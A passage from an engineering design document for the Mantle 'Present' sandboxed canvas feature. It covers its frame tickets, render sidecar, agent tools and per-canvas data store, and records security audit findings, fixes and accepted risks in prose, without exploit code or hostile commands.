(`packages/content/src/presents.ts`), the routes under
`server/web/app/api/presents/`, the frame document
(`packages/share-ui/src/canvas-frame-html.ts`), the canvas runtime
(`packages/app-build/src/canvas-runtime.ts`, served at `/canvas-runtime/`),
`CanvasSandbox` (`packages/share-ui/src/canvas-sandbox.tsx`), and the owner
UI's `/present` folder view and live view in the client repo.

Where it differs from the sections above:

- **The open link (2026-11-02).** Built as section 7.2 says, on its own
  routes (`/s/<token>/canvas/frame-ticket` and `/frame`), with the share
  page's `frame-src 'self'` of section 5.3. The link serves no canvas data
  (`mantle.data` is refused by the presenter). Contact and peer shares,
  link previews with the poster, and `.canvas` export are still to come.
- **P1 turns on less of the kind.** No public link, contact or peer share,
  context ref or `.canvas` export yet (P3). The poster columns exist; the
  poster itself is P2. The last ten versions are kept, with a list route;
  restore is P2 (`present_restore`).
- **The canvas ticket is the frame ticket marked `cv`,** not a new token
  kind: the gate already admits a frame ticket on frame paths only, and each
  verifier refuses the other's ticket, so a canvas ticket never opens an app
  frame and an app ticket never opens a canvas.
- **`frame-ancestors`** also names `http://127.0.0.1:*` and
  `http://localhost:*`: the desktop app serves its renderer from 127.0.0.1
  on a port it picks, and the detached dev frontend runs on localhost.
- **Fonts, the share stylesheet and the runtime answer CORS `*`.** A font is
  a CORS fetch and a sandboxed frame's origin is `null`, so without it every
  face fell back to system fonts (mini-app frames had the same gap).
- **`mantle-kit.css`** (section 6.3, item 3) is not built yet; the Tailwind
  compile on save is.
- **Three.js** ships with OrbitControls as a second module
  (`three/addons/controls/OrbitControls.js`).
- **Pinned versions** are at least two weeks old at build time: Konva
  10.7.1, Motion 13.5.1 (not 14.x), Alpine.js 3.17.4.
- **A new canvas** is indexed by the extractor's drain and sweep, as a new
  drawing is; the quiet period applies to later text changes.

**The P1 security audit** (independent, read only, on the memory core commit
d26d78f5a): ship with fixes. Fixed on the branch: the doctype strip and the
text readers were backtracking regexes a hostile canvas could stall the
server with (now linear scans, tested on hostile input); the canvas ticket
lives 30 seconds (an app's 120) and the frame route has a per-address
limit; the admin's frame read runs in the admin's own scope, as the
member's does; WebRTC is removed in the frame and DNS prefetch is off; a
canvas's own error text is labelled as such. Open for later: a canvas can
navigate its frame to the memory core's own origin, which carries the owner's
cookie on a one-origin box (mini-app frames share this; a gate rule that
refuses cookie auth on a cross-site iframe navigation would close both); a
runaway canvas can freeze the owner UI in the desktop app unless sandboxed
frames get their own process.

## 13. What P2 built, and where it differs

Built on the same branch (not merged), on top of two branches merged into
it: `feat/diagram-guide-tools` (the `diagram_types` and `diagram_guide`
tools, the guide files, site profiles) and `claude/diagram-templates-deb1f7`
(`packages/diagram-templates`: the `flow` and `pid` templates, data in,
static SVG out).

- **The render.** `server/web/lib/render-canvas.ts` draws a canvas in the
  browser sidecar. The page opens a made-up origin
  (`https://canvas.render.invalid`) that request interception answers
  itself: the frame document with its CSP header (the same builder the
  frame route uses) and the vendored files under `/canvas-runtime/`,
  `/share-runtime/`, `/fonts/` and `/Inter/`, read from disk. Every other
  request is refused and reported. No cookie, no ticket and no route is
  involved, so the sidecar holds no credential. Two renders at a time,
  every step under a timeout. The tools reach it through a bridge
  (`packages/tools/src/canvas-render-bridge.ts`) that only the web process
  registers; elsewhere (an MCP stdio process, a worker) a save still lands
  and says it was not drawn.
- **The tools** (`packages/tools/src/builtins-presents.ts`): `present_list`,
  `present_get`, `present_render`, `present_revisions` (reads);
  `present_create`, `present_update` (`edits` find/replace, `source`, or
  template `data`; `if_rev`), `present_restore`, `present_export`;
  `present_delete` (in `present-admin`). Every save is drawn and the picture
  goes to the model with the canvas's errors and refused requests. A save
  that would not load (a CDN import, an outside URL, a library outside the
  set) is refused with every problem listed (`canvasLoadProblems`).
- **The poster** is the save's own picture, stored only while the canvas is
  still at the rev it shows. No background job: section 7.4's queue was not
  needed, as every save already renders.
- **Templates are canvases.** `diagram_render` (in the `diagram` group)
  draws template data without saving. `present_create` and `present_update`
  take `template` and `data`; the canvas imports the template runtime from
  the canvas library set (`@mantle/diagram-templates/browser`, built into
  `/canvas-runtime/` from the app, so the published `@crossworks/app-build`
  names no private package). `present_export` writes a template canvas's
  static SVG, or a PNG at twice the pixels of any other canvas, into
  `files/diagrams`, and returns the `media:` embed line. Re-exporting with
  the same filename and `overwrite: true` keeps the file id. A template's
  SVG comes from a fresh canvas built from its checked data, never from the
  stored source.
- **Agents.** `presenter` (groups `present`, `diagram`, `files`,
  `memory-core`; skills `canvas_authoring`, `writing_style`). Draftsman
  gains `present` and a template path in `diagram_design` for P&IDs and
  process flows. The persona gains `present-read`; `specialist_routing` and
  `visual_answers` name the Presenter.
- **Differences from section 8.2:** no `show_present` and no `.canvas`
  import or export yet (P3). `present_export` here is the static copy for
  pages, not the `.canvas` file. No folder argument on `present_create`: a
  canvas lands by the home rule, as a formula does (one more A8 exemption,
  `a8Exempt` 102 to 103).
- **No `eval:route` cases.** `eval:route` scores passage retrieval, not
  which specialist a turn hands work to, so it cannot measure the Presenter
  routing. A delegation eval is its own piece of work.
- **TypeScript:** `allowImportingTsExtensions` is on in the base config,
  because `@mantle/diagram-templates` imports with `.ts` extensions (its
  scripts run under Node's type stripping). Every typecheck in the repo
  runs with `--noEmit`, which the option needs.

**The P2 security audit** (independent, read only, on the memory core commit
9f0a08f7b): ship with fixes. Fixed on the branch:

- The sidecar's browser could still reach the outside without passing
  interception: WebRTC from a fresh iframe, DNS hints. Each render now
  connects with its own launch flags (no name resolves, every request goes
  to a proxy that is not there, loopback included, and WebRTC sends no UDP
  past it), WebRTC is removed in every frame before any canvas script, and
  the frame answer turns DNS prefetch off. Checked on browserless v2.57.0:
  the flags reach the browser, and a canvas finds no WebRTC in its window
  or in an iframe it makes.
- A template export trusted the stored canvas, whose script an editor can
  change. The export now draws a fresh canvas built from the checked data,
  and refuses an SVG with a namespace prefix, a numeric character reference
  or over 3 MB, on top of `checkStaticSvg`.
- What a canvas prints and reports about itself is capped where it is
  gathered (50 lines of 300 characters; the SVG at 3 MB), and labelled as
  the canvas's own text in the reply to the model.
- An export replaces a file only with `overwrite: true` (a client-sourced
  turn's overwrite waits, as `file_create`'s does), and never writes the
  poster (it may run for a reader).
- At most six renders wait for the two slots; past that a render is
  refused at once. Connecting to the sidecar counts against the 45 second
  budget. The model gets fixed error text; the detail goes to the log.
- A template title with `$&` or `$'` is now kept as text.

The re-audit of the fixes (commit eff649771): ready for review. Fixed
after it: the caps on what a canvas says about itself run again on the
server side (the ones inside the page run in the canvas's own world, which
can replace Array and String); a page that opens after the budget ran out
is closed; a bare DevTools endpoint (development only) logs that renders
run without the network lock; `present_restore` runs the save-time load
check. The probe the page runs is now plain JavaScript source: the
TypeScript runner's `__name` helper had broken template renders in a real
browser, which the stand-in browser of the unit test could not show.

Open for later: one login can still take both slots and the queue for a
render's length (no per-login fairness); the canvas's text reaches the
model with a note, not under the `untrusted` fence, which dispatch sets.

**The final audit of the Present system** (five independent read-only
audits on memory core 6273c382b and client 0861657a), fix round. Security:

- The owner UI's frame could show another site: a canvas that navigates
  its frame in its head made the other page the frame's first load. Now
  the frame proves itself: the frame-ticket route returns a nonce derived
  from the ticket under a key of this memory core, the frame's prelude holds it
  in a closure (the script removes itself) and posts it with `ready`, and
  `CanvasSandbox` takes the frame down on a load with no proof, on any load
  after the proof, and when no proof comes within 20 seconds (a page that
  never finishes loading). The iframe also requires its CSP of whatever
  loads in it (`csp`, embedded enforcement; the frame route answers
  `Allow-CSP-From`), and the desktop app refuses a canvas frame's
  navigation before it leaves (`will-frame-navigate`). Checked in headless
  Chrome: a jump in the head, after load, through a link, to a page that
  allows the CSP, and to a page that never ends are all taken down, and a
  page that posts `ready` without the nonce is never shown. Left: in a
  browser the navigation request itself still leaves (no CSP directive
  stops it, and the Navigation API does not fire for an opaque frame's
  navigations), carrying only what the canvas holds (its own content and
  its 30 second ticket).
- Render output is bounded: at most 4K pixels with the scale lowered to
  fit, a PNG over 6 MB is taken again as a JPEG, one still over is refused;
  the model sees a picture only under 3.5 MB, and the poster is kept only
  as a PNG under 2 MB. An 8000x8000 noise canvas at 2x comes back as a
  2.9 MB JPEG.
- The render page keeps the probe's built-ins where the canvas cannot
  change them, caps every console message and their count in the page, and
  turns an uncaught error into one short line; the probe answers JSON text
  of bounded length. A canvas printing 2000 messages of 2 MB returns in 2
  seconds with short lines.
- `present_export` has no key area (open only to an all-areas key);
  `present_delete` is peer risky; every tool that returns canvas text is
  fenced as data (`outside.untrusted`) and the reply says so; renders are
  limited per caller (one at a time, 20 in 5 minutes).

Correctness, from the same audit:

- The renderer moved into `@mantle/tools` (`canvas-render/sidecar.ts`,
  `frame-document.ts`) and is registered by server/api, where the agent
  turns run, and server/mcp, as well as server/web; before, every canvas
  Presenter saved from a chat turn was undrawn. A background worker says
  plainly that it draws nothing.
- `diagram_guide` replies stay under the 32 KB inline cap: a template type
  (`flow`, `pid`) gets its data contract with a complete example (under 16
  KB), a long guide comes in parts, `variant` keeps one chart variant, and
  a site profile is capped at 6 KB and labelled as data.
- `present_update` saves edits and data against the rev just read;
  `present_export` overwrites only an earlier export of the same canvas
  (`exportOf` on the file) and returns no picture; the sidecar connect has
  its own timeout; a manual rename survives saves that keep the head's
  title; the index flush backs off and isolates each canvas.

The drawing path: `docs/diagram-guides/mantle/type-flow.md` and the pid
guide's template data section (both examples validate in a test), the site
profile's `json profile` block filled in as the data's `profile`, the
template self-check catching what the busy column sample got wrong
(circuit boxes that take in other items, lines through labels, the line,
crossing and width budgets), THIRD-PARTY-NOTICES with dagre and the
vendored guides' MIT text, and five unlicensed logos left out.

Deferred: circuits drawn as hulls (the self-check warns instead); per-login
fairness beyond one render at a time and 20 in 5 minutes; the poster has no
reader until P3's cards; the pid data model's next steps (tees, branches,
bypasses, nozzles, instrument loops across sheets).

**Library versions and guides** (Jason, 2026-10-24). The canvas runtime pins
motion 14.6.0, konva 10.9.0, katex 0.19.1 (exact; its woff2-only patch
regenerated) and alpinejs 3.17.5; echarts 6.1.0, d3 7.9.0, three 0.186.1 and
reveal.js 6.0.2 were already the latest. These four are days old when
pinned, against the two-week rule section 12 records: a decision to bump,
not an accident. Motion 14's one breaking change removes internal APIs no
canvas, skill or test used.

`canvas_library(name)` returns our own guide to one library, from
`docs/canvas-libraries/` (3 to 6 KB each, the largest three.js at about 5
KB): its import, core API, what changed from versions a model knows, the
canvas rules, and one example canvas. A test pins each guide to the pinned
version (a bump without a new guide fails), and another renders every
example in a real Chrome through the canvas pipeline with the sidecar's
launch flags: no console error, no refused request, not blank. The tool is
in the `present` group (Presenter and Draftsman) and on the MCP surface;
`canvas_authoring` lists the libraries one line each and says to call it
before using any of them. The theme tokens are `oklch()`, which ECharts,
Konva and three.js cannot parse, so each chart guide carries a small
`token()` helper that converts one to `rgb()`.

**The re-audit of the fix round** (memory core 19e2832b6, client 00006d6a), its
round:

- The frame prelude reads `window.parent` once, first, and posts `ready`,
  errors and the theme check through that: `parent` is replaceable, so a
  canvas that set it to an object of its own was handed the nonce at load.
  The real parent is another origin's window, whose `postMessage` a canvas
  cannot change. A test runs the prelude, then a canvas that swaps the
  parent, and the nonce reaches only the real one. Still open on the web: a
  canvas can navigate its frame away and carry what it holds (its own text
  and its 30 second ticket) in the address. In Firefox and Safari, which
  ignore the iframe's `csp` attribute, the page it reaches has the network.
  The parent takes that page down, but the request has already gone. The
  desktop app refuses the navigation before it leaves. Jason accepted this
  on 2026-10-24: it is documented here and in the Present guide
  (docs/guide/06-help/present.md), not closed.
- A render page starts no worker (`worker-src 'none'` in the render's
  CSP): a worker's console reached the renderer past the page's caps. No
  library of the runtime needs one (Plotly only for its map tiles, which
  need the network). A live frame keeps blob workers.
- `diagram_guide` puts the site profile inside the data fence and no longer
  tells the model to follow it; an untrusted tool's error is fenced too
  (after the sanitizer, which strips markers), and `present_list` is
  fenced. The profile's `json profile` block is read from the whole file,
  past the guide's cut, and the guide's pages and the profile's cut are
  measured in JSON bytes, so a profile in another script stays inline.
- An API key at the frame ticket: no change. The gate already refuses a
  key on this row with a 401 before the handler runs (a key login exists
  only on an /api/v1 row), as the A4 guard sweep pins for every key
  credential.
- A sidecar connect that answers after its timeout is dropped.
- A canvas whose index flush fails (a lock held past 2 seconds) is passed
  over for 5 minutes, so the same oldest rows cannot starve the rest.
- A pid canvas keeps the profile it was saved with; the pid guide says how
  to redraw one with the profile as it is now.
- The owner UI's Full screen follows the sandbox's own up and down signal
  (`onDown`), not the text of its error.
- The canvas frame ticket counts an Admin user too, as main's app limits do
  since v0.300.142, without their app text.

## 14. Present in Pages

A page holds a canvas as `![Title](present:<id>)`, an image node with
`presentId`, the shape of a drawing's embed (`draw:`). It is a live
reference: the page shows the canvas's latest snapshot (the poster its last
save with a look drew) and opens the canvas itself.

- **The snapshot.** GET `/api/presents/:id/poster` answers the stored PNG in
  the caller's scope, an asset route like a drawing's SVG (the `?at=` token,
  the render cookie, a member's read); `?meta=1` answers the title, the rev
  and whether the picture is current. A canvas the caller may not read is a
  404 in both shapes. The route never renders: a page view spends no
  sidecar time. When the canvas was saved after its picture, the page says
  a newer version exists (the simpler of the two choices, and correct: the
  poster is redrawn on every save that looks).
- **Rights.** The canvas's own. The live view is the Present frame, with its
  ticket and nonce proof (section 13); the page reader's access to the page
  opens nothing of the canvas. A canvas is no embed edge (node_embeds,
  migration 0208): it never gains readers through a page, and "Grant these
  too" does not offer it.
- **The owner UI.** The image node draws a figure around the snapshot with a
  caption bar; a stamp marks its state for this reader (live, stale, none,
  hidden). A click opens the live canvas over the page's display area
  (`CanvasEmbedHost`, client canvas-embed.tsx) with the standard header,
  Back to page, Full screen and Open in Present; in the editor only the bar
  opens it. Any login that may read the canvas opens it, as in Present.
- **Share links, print, Word.** `/s/:token/present/:presentId` serves the
  snapshot of a canvas the shared page or note embeds, only when the link
  serves it (the owner adds it to the served list, which already offers
  what a page's text names); the share page places a placeholder for any
  other. Never the frame. Print and Word carry the snapshot. The mobile
  apps show the snapshot only.
- **Agents.** `present_create`, `present_update` and `present_get` return
  `page_embed`; `canvas_authoring` and `page_editing` say to use it for a
  page and `present_export` only for outside Mantle.

## 15. The data store (DWG phase 7a)

A canvas runs with no network, no cookies and no storage, so it could not
keep anything a viewer adds. Phase 7a gives it a small store, memory core side,
with no SDK: the frame's prelude defines `window.mantle.data` (`get`, `set`,
`delete`, `list`, `info`, `clear`), each a promise.

- **Transport.** The frame posts `{v:1, kind:'data', n, id, op, bucket,
key, json, everyone, by}` to its parent, only after `ready` (the parent
  takes nothing before the nonce proof). `n` is the proof's nonce again,
  held in the prelude's closure: the parent (share-ui CanvasSandbox, with
  canvas-data-bridge.ts) takes a data message only from its own frame
  (`e.source`), after the proof, and only with that nonce, so a page the
  frame navigated to (the same window) sends nothing it takes. The served
  document also says `leaving` (with the nonce) as it unloads, and the
  parent takes the frame down then, before the next page runs. The parent
  checks every field and forwards the call to this canvas's own API
  (`/api/presents/:id/data`) with its own credential, at most 8 at once and
  30 s each. The message names no canvas and no login; the canvas never
  holds a token. A canvas that never calls it sends nothing. With no parent
  (a render, the poster, an export) reads answer empty and writes refuse.
- **Storage.** `canvas_data` (migration 0338): one row per (canvas, key) in
  `shared`, per (canvas, login, key) in `mine`; jsonb values, at most 64 KB
  each as stored (what every cap counts) and 64 levels deep, 1 MB and 1000 entries per canvas, every login's
  `mine` together at most 75% of that (so `shared` always keeps a quarter),
  256 KB and 200 entries per login in `mine`
  (@mantle/content-core/canvas-data). Never a canvas revision: nothing
  touches `presents`.
- **Rights.** The canvas's own. `shared`: every reader reads; writing asks
  Write on the canvas (the right a source save asks). `mine`: every reader
  writes and reads their own entries; a user with Write on the canvas (its
  Moderators and Write grants; the owner) lists everyone's, removes any of
  them, and may clear the canvas's data (moderation). A `shared` entry
  names its writer (`by.name`) to every reader, and gives the writer's
  login id (`by.id`) only to a user with Write. A read-only copy is never
  written. Reads run in the caller's scope under the row rule. Writes are
  two SECURITY DEFINER functions (mantle_canvas_data_put and
  mantle_canvas_data_delete), called in the login's own scope
  (packages/content/src/canvas-data.ts): they take the login from the
  scope, check the canvas's rights and the caps under an advisory lock on
  the canvas, and hold the canvas row against a delete until they commit.
  No role writes the table itself.
- **Accepted risk: a hostile canvas source.** A user with Write on the
  canvas can change its source, and that source can read the store (every
  reader's view of it, as each opens the canvas) and navigate its frame out
  with what it read in the URL. Write already reads everything this store
  holds (it lists everyone's `mine`), and the host's `frame-src` blocks a
  navigation off the memory core; the rest (another page of the memory core's own
  origin) is the same exposure as any canvas Write can author (5.3).
- **Agents.** `present_get` with `data: true` returns `store`: `shared`,
  the user's own `mine` and, with Write, `everyone`. Under its own key, so a
  template canvas's template `data` stays beside it. The canvas_authoring skill and
  canvas_library `data` (what an MCP client reads) carry one text
  (CANVAS_DATA_HOWTO).
- **Share links.** `/s` shows a canvas's snapshot only, never the live
  frame, so a link reader never reads or writes the store.
- **Later.** Meeting mode's "Save markup" (phase 7) uses the `shared`
  bucket. Export "with data" is not built.
